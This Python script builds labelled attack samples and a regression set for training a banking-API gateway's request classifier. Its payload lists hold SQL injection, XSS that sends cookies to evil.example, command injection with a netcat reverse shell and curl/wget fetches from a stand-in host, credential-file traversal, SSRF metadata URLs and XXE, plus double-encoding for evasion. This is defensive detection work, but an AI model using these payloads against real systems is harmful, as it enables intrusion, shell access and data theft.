"""Build the banking-API attack seeds and gold regression set used by the in-gateway trainer.

    python datasets/build_datasets.py

Outputs (deterministic, seed=2026):
  datasets/attack_seeds.jsonl  - attack rows mixed into every retraining run (label 1):
                                 banking-API payloads + the generic legacy shop seeds
  datasets/gold_eval.jsonl     - held-out regression gate: banking normals (0) + attacks (1)

Leakage control: the seeds and the gold set use DIFFERENT payload lists, and the gold
normals use a different vocabulary from attacker/normal_traffic.py (which produces the
normal rows the gateway logs and later learns from). The gate therefore checks that a new
model generalises, rather than that it memorised its own training rows.

The previous e-commerce-shop versions of both files are kept in datasets/legacy_shop/.
"""
from __future__ import annotations

import json
import random
import sys
from pathlib import Path
from urllib.parse import quote, quote_plus

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from gateway.features import extract_features  # noqa: E402

OUT_DIR = Path(__file__).resolve().parent
SEED = 2026

# --------------------------------------------------------------------------------------
# Attack payloads. SEED_* feed training; GOLD_* are held out for the regression gate.
# --------------------------------------------------------------------------------------
SEED_PAYLOADS: dict[str, list[str]] = {
    "sqli": [
        "' OR '1'='1", "1' OR 1=1--", "admin'--", "' UNION SELECT username, password_hash FROM customers--",
        "1; DROP TABLE accounts", "' AND SLEEP(5)--", "1' AND extractvalue(1,concat(0x7e,version()))--",
        "' OR 'x'='x", "x' UNION ALL SELECT NULL,NULL,NULL--", "1 OR 1=1",
    ],
    "xss": [
        "<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>", "<svg onload=alert(1)>",
        "javascript:alert(1)", "\"><script>fetch('//evil.example/'+document.cookie)</script>",
        "<iframe src=javascript:alert(1)>", "<body onload=alert('xss')>",
    ],
    "cmdi": [
        "; cat /etc/passwd", "&& whoami", "| id", "$(curl http://evil.example/x.sh)", "`uname -a`",
        "; nc -e /bin/sh 10.0.0.1 4444", "|| ls -la /",
    ],
    "traversal": [
        "../../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "....//....//etc/shadow",
        "/proc/self/environ", "../../../root/.ssh/id_rsa",
    ],
    "code_injection": [
        "__import__('os').system('id')", "eval('1+1')", "os.system('whoami')", "exec('import os')",
        "require('child_process').exec('id')",
    ],
    "ldap": ["*)(uid=*))(|(uid=*", "*)(|(objectClass=*)", "admin*)((|userPassword=*)"],
    "ssrf": ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/computeMetadata/v1/"],
    "xxe": ['<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>'],
}

GOLD_PAYLOADS: dict[str, list[str]] = {
    "sqli": [
        "' or 'a'='a", "9' OR 2=2 --", "' UNION SELECT email, kyc_status FROM customers --",
        "'; WAITFOR DELAY '0:0:5'--", "1' AND pg_sleep(3)--", "' OR ''='", "1) OR (1=1",
        "' union select 1,2,3,4 --",
    ],
    "xss": [
        "<ScRiPt>prompt(1)</ScRiPt>", "<img src=1 onerror=confirm(1)>", "<details open ontoggle=alert(1)>",
        "<a href=\"javascript:alert(2)\">x</a>", "<object data=\"data:text/html,<script>alert(1)</script>\">",
    ],
    "cmdi": ["; ls /var/www", "&& cat /etc/hosts", "| whoami", "$(id)", "; wget http://evil.example/m -O /tmp/m"],
    "traversal": ["../../../etc/hosts", "..%2f..%2f..%2fetc%2fpasswd", "../../../../windows/system32/drivers/etc/hosts"],
    "code_injection": ["__import__('subprocess').check_output('ls')", "subprocess.run('id')", "eval(\"__builtins__\")"],
    "ldap": ["*)(cn=*))(|(cn=*", "x*)(&(uid=*)"],
    "ssrf": ["http://169.254.169.254/latest/user-data", "http://100.100.100.200/latest/meta-data/"],
}

# Where an attacker can inject into the banking API: (method, path, location, field)
INJECTION_POINTS = [
    ("GET", "/api/customers", "query", "q"),
    ("GET", "/api/accounts", "query", "q"),
    ("GET", "/api/items", "query", "q"),
    ("POST", "/api/login", "body", "username"),
    ("POST", "/api/transactions/deposit", "body", "note"),
    ("POST", "/api/transactions/transfer", "body", "note"),
]

# Gold normals: vocabulary deliberately different from attacker/normal_traffic.py
GOLD_NAMES = ["kowalski", "lindqvist", "frank", "iris", "jack", "elena", "clara", "david", "mercer4", "chen 12"]
GOLD_NOTES = [
    "Tuition fee Q1", "Car loan EMI", "Water bill", "Pocket money", "Freelance invoice 2291",
    "Refund from store", "Medical expenses", "Holiday booking", "Charity donation", "Netflix",
    "Transfer to savings", "School bus fee",
]


def _encode(payload: str, level: int) -> str:
    if level == 0:
        return payload
    if level == 1:
        return quote(payload, safe="")
    return quote(quote(payload, safe=""), safe="")  # double URL-encoding (evasion)


def _request(method: str, path: str, location: str, field: str, value: str, rng: random.Random) -> dict:
    if location == "query":
        extra = rng.choice(["", f"&limit={rng.choice([5, 10, 25])}"])
        return {"method": method, "path": path, "query": f"{field}={quote_plus(value) if '%' not in value else value}{extra}", "body": ""}
    if path == "/api/login":
        body = {"username": value, "password": "x"}
    elif path.endswith("transfer"):
        body = {"from_account": f"ACC-{100000 + rng.randint(1, 250)}", "to_account": f"ACC-{100000 + rng.randint(1, 250)}",
                "amount_cents": rng.randint(100, 9000), "note": value}
    else:
        body = {"account_number": f"ACC-{100000 + rng.randint(1, 250)}", "amount_cents": rng.randint(100, 9000), field: value}
    return {"method": method, "path": path, "query": "", "body": json.dumps(body, separators=(",", ":"))}


def _with_features(rec: dict) -> dict:
    rec["features"] = extract_features(rec["method"], rec["path"], rec["query"], rec["body"])
    return rec


def build_attacks(payloads: dict[str, list[str]], rng: random.Random, per_payload: int) -> list[dict]:
    rows = []
    for category, items in payloads.items():
        for p in items:
            points = rng.sample(INJECTION_POINTS, k=min(per_payload, len(INJECTION_POINTS)))
            for i, (method, path, loc, field) in enumerate(points):
                level = i % 3 if loc == "query" else (1 if i % 2 else 0)
                rec = _request(method, path, loc, field, _encode(p, level), rng)
                rec.update({"label": 1, "category": category, "is_encoded": level > 0})
                rows.append(rec)
    return rows


def build_gold_normals(rng: random.Random, n: int) -> list[dict]:
    rows = []
    for _ in range(n):
        kind = rng.randrange(9)
        acct = f"ACC-{100000 + rng.randint(1, 250)}"
        if kind == 0:
            rec = {"method": "GET", "path": "/api/customers", "query": f"q={quote_plus(rng.choice(GOLD_NAMES))}&limit={rng.choice([5, 10, 20])}", "body": ""}
        elif kind == 1:
            rec = {"method": "GET", "path": "/api/accounts", "query": f"q={rng.choice([acct, rng.choice(GOLD_NAMES)])}", "body": ""}
        elif kind == 2:
            rec = {"method": "GET", "path": "/api/transactions", "query": f"limit={rng.choice([15, 30, 100])}", "body": ""}
        elif kind == 3:
            rec = {"method": "GET", "path": f"/api/users/{rng.randint(1, 250)}", "query": "", "body": ""}
        elif kind == 4:
            rec = {"method": "GET", "path": rng.choice(["/api/cards", "/api/beneficiaries", "/api/accounts"]),
                   "query": rng.choice(["", f"limit={rng.choice([5, 20, 50])}", f"limit=10&offset={rng.randint(0, 200)}"]), "body": ""}
        elif kind == 5:
            rec = {"method": "POST", "path": "/api/login", "query": "",
                   "body": json.dumps({"username": rng.choice(["alice", "bob", "grace.chen27", "jack.patel20"]), "password": "Pa55word-" + str(rng.randint(10, 99))}, separators=(",", ":"))}
        elif kind == 6:
            rec = {"method": "POST", "path": "/api/transactions/deposit", "query": "",
                   "body": json.dumps({"account_number": acct, "amount_cents": rng.randint(100, 500_000), "note": rng.choice(GOLD_NOTES)}, separators=(",", ":"))}
        elif kind == 7:
            rec = {"method": "POST", "path": "/api/transactions/withdraw", "query": "",
                   "body": json.dumps({"account_number": acct, "amount_cents": rng.randint(100, 40_000), "note": rng.choice(GOLD_NOTES)}, separators=(",", ":"))}
        else:
            rec = {"method": "POST", "path": "/api/transactions/transfer", "query": "",
                   "body": json.dumps({"from_account": acct, "to_account": f"ACC-{100000 + rng.randint(1, 250)}",
                                       "amount_cents": rng.randint(100, 90_000), "note": rng.choice(GOLD_NOTES)}, separators=(",", ":"))}
        rec.update({"label": 0, "category": "benign", "is_encoded": False})
        rows.append(rec)
    return rows


def _write(path: Path, rows: list[dict]) -> None:
    with path.open("w", encoding="utf-8", newline="\n") as f:
        for r in rows:
            f.write(json.dumps(r) + "\n")


def main() -> None:
    rng = random.Random(SEED)
    seeds = [_with_features(r) for r in build_attacks(SEED_PAYLOADS, rng, per_payload=4)]
    for r in seeds:
        r["attack_type"] = r.pop("category")
        r.pop("label", None)
        r.pop("is_encoded", None)
    # Generic attack payloads from the original shop seeds stay in training: an SQLi string is
    # an attack on any API, and dropping them would make a retrained model forget them.
    legacy_seeds = OUT_DIR / "legacy_shop" / "attack_seeds.jsonl"
    if legacy_seeds.exists():
        for line in legacy_seeds.read_text(encoding="utf-8").splitlines():
            if line.strip():
                rec = json.loads(line)
                rec["source"] = "legacy_shop"
                seeds.append(_with_features(rec))
    gold = build_gold_normals(rng, 120) + build_attacks(GOLD_PAYLOADS, rng, per_payload=3)
    gold = [_with_features(r) for r in gold]
    rng.shuffle(gold)
    _write(OUT_DIR / "attack_seeds.jsonl", seeds)
    _write(OUT_DIR / "gold_eval.jsonl", gold)
    n_attack = sum(r["label"] for r in gold)
    print(f"attack_seeds.jsonl: {len(seeds)} rows | gold_eval.jsonl: {len(gold)} rows ({len(gold) - n_attack} normal, {n_attack} attack)")


if __name__ == "__main__":
    main()
